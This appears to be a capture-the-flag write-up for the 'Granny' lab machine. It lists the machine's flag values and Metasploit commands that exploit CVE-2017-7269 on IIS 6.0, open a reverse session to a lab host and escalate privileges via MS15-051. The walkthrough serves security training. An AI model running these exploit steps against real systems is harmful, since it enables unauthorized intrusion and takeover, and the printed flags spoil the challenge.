# Granny Machine
![alt text](assets/image.png)

## Tools 
- Nmap 
- Metasploit 

## Vuln
- CVE-2017-7269
- CVE-2015-1701

## Flags
- user Flag: 700c5dc163014e22b3e408f8703f67d1
- root Flag: aa4beed1c0584445ab463a6747bd06e9

# Practice 
## Scanning
![alt text](assets/image-1.png)

###  Analysis 
- OS: Windows 
- PORT 80
- Banner: Microsoft-IIS/6.0 => CVE-2017-7269

Reference: https://nvd.nist.gov/vuln/detail/cve-2017-7269

## Attack 
### Start
<pre>
$ msfconsole
$ search CVE-2017-7269 
</pre>
### Exploit 
<pre>
use exploit/windows/iis/iis_webdav_scstoragepathfromurl
set RHOST 10.10.10.15
set LHOST 10.10.14.27
run 
</pre>
![alt text](assets/image-2.png)
### Privilege Escalation
![alt text](assets/image-3.png)
#### Check
<pre>
$ search local_exploit_suggester
$ use post/multi/recon/local_exploit_suggester
$ set session 1
$ run 
</pre>
![alt text](assets/image-4.png)
#### exploit session
<pre>
$ use use exploit/windows/local/ms15_051_client_copy_image
$ set session 1
$ set LHOST 10.10.14.27
# set LPORT 4445
$ run
</pre>
![alt text](assets/image-5.png)

# Find Flags
 - User Flag: C:\Documents and Settings\Lakis\Desktop\user.txt
 - Root Flag: C:\Documents and Settings\Administrator\Desktop\root.txt